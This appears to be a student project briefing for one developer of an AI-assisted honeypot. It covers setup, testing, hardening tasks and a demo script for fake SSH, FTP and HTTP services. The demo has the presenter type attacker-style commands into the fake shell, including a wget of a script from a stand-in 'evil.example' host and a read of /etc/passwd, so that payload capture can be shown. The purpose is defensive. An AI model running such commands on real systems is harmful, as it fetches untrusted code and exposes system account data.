# Adham Sobhy — Honeypot Developer

**Owns:** all services in `ai_honeypot/honeypot/` — SSH, FTP, HTTP, logger, VFS, quarantine.
**Demo part:** the honeypot itself — services, SSH fake shell, payload capture.

Tasks: A1–A8 (see `AI_Honeypot_Workload_Plan.docx`). Most are built; your remaining job is **A8 hardening + verification**.

---

## 1. Get it running (do first — blocks everyone)

```bash
cd ai_honeypot
pip install -r requirements.txt
python gui.py
```

In the console: tick **SSH, FTP, HTTP** → Advanced mode ON → **START**.
Status bar should show `Live · SSH:2222 · FTP:2121 · HTTP:8080 + dashboard`.

Or headless:
```bash
python run_demo.py services
```

**Verify:**
```bash
python -m pytest tests/ -q     # expect 19 passed
python run_demo.py status      # shows session/log counts
```

## 2. Your remaining tasks (A8)

- [ ] **Realism pass** — banners/delays/errors look plausible (`honeypot/ssh_server.py`, `ftp_server.py`, `http_server.py`)
- [ ] **Edge cases** — already fixed: slow auth (>30s), exec mode (`ssh host 'cmd'`), idle shells (300s timeout). Re-verify after any changes.
- [ ] **Survive Maged's Kali run** — when Maged attacks from the `lab` network, watch for crashes; fix and note in report

## 3. How to demo your part (2 min)

1. Point at the three service cards: *"fake SSH/FTP/HTTP services — operator picks which to expose"*
2. Open PowerShell:
   ```powershell
   ssh -p 2222 admin@127.0.0.1
   ```
   Wrong password ×2 → 3rd gets you in → fake shell. Run:
   ```
   whoami
   ls -la
   cat /etc/passwd
   wget http://evil.example/bot.sh
   exit
   ```
3. Show the evidence:
   ```bash
   type data\logs\sessions.jsonl | findstr /C:"127.0.0.1"   # your session logged
   dir data\quarantine                                     # bot.sh captured + sha256
   ```
4. Say: *"every keystroke is timed — that's the biometric feature set for the ML."*

## 4. Know your code cold (doctor will ask)

| File | One-liner |
|---|---|
| `honeypot/ssh_server.py` | paramiko SSH server; auth accepts on 3rd try; 180s slow-auth window; exec + interactive shell; keystroke timing |
| `honeypot/ftp_server.py` | pure-socket FTP; USER/PASS, LIST, PASV, STOR→quarantine |
| `honeypot/http_server.py` | Flask CMS + login POST capture + dir-bust catch-all |
| `honeypot/logger.py` | JSONL session logger — one record per session |
| `honeypot/vfs.py` | virtual filesystem for the fake shell |
| `honeypot/llm_shell.py` | Ollama-backed shell (disabled by default; canned fallback) |
| `honeypot/quarantine.py` | payload capture: sha256 + strings extraction |

**Stretch mention:** `config.yaml → llm.enabled: true` + `ollama pull qwen2.5:3b` enables the adaptive LLM shell.
